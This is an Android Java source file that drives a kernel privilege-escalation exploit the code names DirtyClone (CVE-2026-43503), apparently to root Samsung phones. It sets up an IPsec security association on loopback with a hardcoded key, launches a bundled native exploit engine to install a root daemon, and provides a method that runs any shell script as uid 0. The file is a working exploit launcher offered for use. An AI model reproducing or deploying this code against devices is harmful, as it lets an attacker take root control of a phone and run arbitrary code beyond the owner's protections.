package com.zektopic.m21oc;

import android.content.Context;
import android.net.IpSecAlgorithm;
import android.net.IpSecManager;
import android.net.IpSecTransform;
import android.os.Build;

import java.io.BufferedReader;
import java.io.File;
import java.io.InputStreamReader;
import java.net.DatagramSocket;
import java.net.InetAddress;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;
import java.util.Locale;
import java.util.Map;

/**
 * Minimal DirtyClone (CVE-2026-43503) root helper for the M21 OC app.
 *
 * Uses the bundled libdcengine.so (from DWRoot engines/dc, GPL-3.0) as a
 * separate process. The app creates the AES-GCM ESP-in-UDP SA via IpSecManager
 * itself and hands the parameters to the engine through DC_SA_* env vars
 * (Samsung Android 11 cannot run the app_process SaBroker from the shell
 * domain). Once the init relay and root daemon are up, commands are executed
 * via `libdcengine.so -C -c <script>` as uid 0 in u:r:shell:s0.
 */
final class DirtyCloneRoot {

    interface Reporter {
        void report(String line);
    }

    private static final byte[] GRO_KEY = new byte[] {
            0x53,0x48,0x49,0x46,0x54,0x5f,0x4b,0x45,0x59,0x5f,
            0x50,0x4f,0x43,0x21,0x21,0x21,(byte)0xca,(byte)0xfe,(byte)0xba,(byte)0xbe
    };

    private DirtyCloneRoot() {}

    private static File engine(Context ctx) {
        return new File(ctx.getApplicationInfo().nativeLibraryDir, "libdcengine.so");
    }

    private static int run(File bin, List<String> args, Map<String, String> env, Reporter rep) throws Exception {
        ProcessBuilder pb = new ProcessBuilder(args);
        pb.redirectErrorStream(true);
        if (env != null) pb.environment().putAll(env);
        Process p = pb.start();
        try (BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {
            for (String line; (line = r.readLine()) != null; ) rep.report(line);
        }
        return p.waitFor();
    }

    /** Ensure the DirtyClone root daemon is running; installs it if needed. */
    static boolean ensureRoot(Context ctx, Reporter rep) throws Exception {
        if (Build.VERSION.SDK_INT < 28) {
            rep.report("DirtyClone requires Android 9+ (IpSecManager)");
            return false;
        }
        File bin = engine(ctx);
        if (!bin.exists()) {
            rep.report("libdcengine.so missing");
            return false;
        }

        // Fast path: daemon already installed and alive (e.g. by DWRoot).
        // --connect requires an existing daemon and never runs the exploit;
        // --serve and --connect are mutually exclusive, so pair --connect with
        // a trivial command rather than --serve.
        List<String> probe = new ArrayList<>();
        probe.add(bin.getAbsolutePath());
        probe.add("-C");
        probe.add("-c");
        probe.add("true");
        int prc = run(bin, probe, null, line -> {});
        if (prc == 0) {
            rep.report("DirtyClone daemon already active");
            return true;
        }

        // Install: create the IpSec SA in this app process, then run the engine.
        IpSecManager ipsec = (IpSecManager) ctx.getSystemService(Context.IPSEC_SERVICE);
        if (ipsec == null) { rep.report("IpSecManager unavailable"); return false; }
        IpSecManager.UdpEncapsulationSocket encap = null;
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecTransform transform = null;
        try {
            encap = ipsec.openUdpEncapsulationSocket();
            InetAddress lo = InetAddress.getByName("127.0.0.1");
            spi = ipsec.allocateSecurityParameterIndex(lo);
            int senderPort;
            try (DatagramSocket s = new DatagramSocket(0, lo)) {
                senderPort = s.getLocalPort();
            }
            transform = new IpSecTransform.Builder(ctx)
                    .setAuthenticatedEncryption(new IpSecAlgorithm(
                            IpSecAlgorithm.AUTH_CRYPT_AES_GCM, GRO_KEY, 128))
                    .setIpv4Encapsulation(encap, senderPort)
                    .buildTransportModeTransform(lo, spi);

            Map<String, String> env = new HashMap<>();
            env.put("DC_SA_PORT", String.valueOf(encap.getPort()));
            env.put("DC_SA_SPI", String.format(Locale.US, "%08x", spi.getSpi()));
            env.put("DC_SA_SENDER", String.valueOf(senderPort));
            rep.report("Starting DirtyClone root (SA encap=" + encap.getPort()
                    + " spi=0x" + Integer.toHexString(spi.getSpi()) + ") ...");

            List<String> install = new ArrayList<>();
            install.add(bin.getAbsolutePath());
            install.add("-v");
            install.add("-S");
            int rc = run(bin, install, env, rep);
            if (rc != 0) {
                rep.report("DirtyClone install failed rc=" + rc);
                return false;
            }
            rep.report("DirtyClone root daemon is up");
            return true;
        } finally {
            try { if (transform != null) transform.close(); } catch (Throwable ignored) {}
            try { if (spi != null) spi.close(); } catch (Throwable ignored) {}
            try { if (encap != null) encap.close(); } catch (Throwable ignored) {}
        }
    }

    /** Run a shell script through the DirtyClone root daemon. */
    static int rootCommand(Context ctx, String script, Reporter rep) throws Exception {
        File bin = engine(ctx);
        List<String> args = new ArrayList<>();
        args.add(bin.getAbsolutePath());
        args.add("-C");
        args.add("-c");
        args.add(script);
        return run(bin, args, null, rep);
    }
}
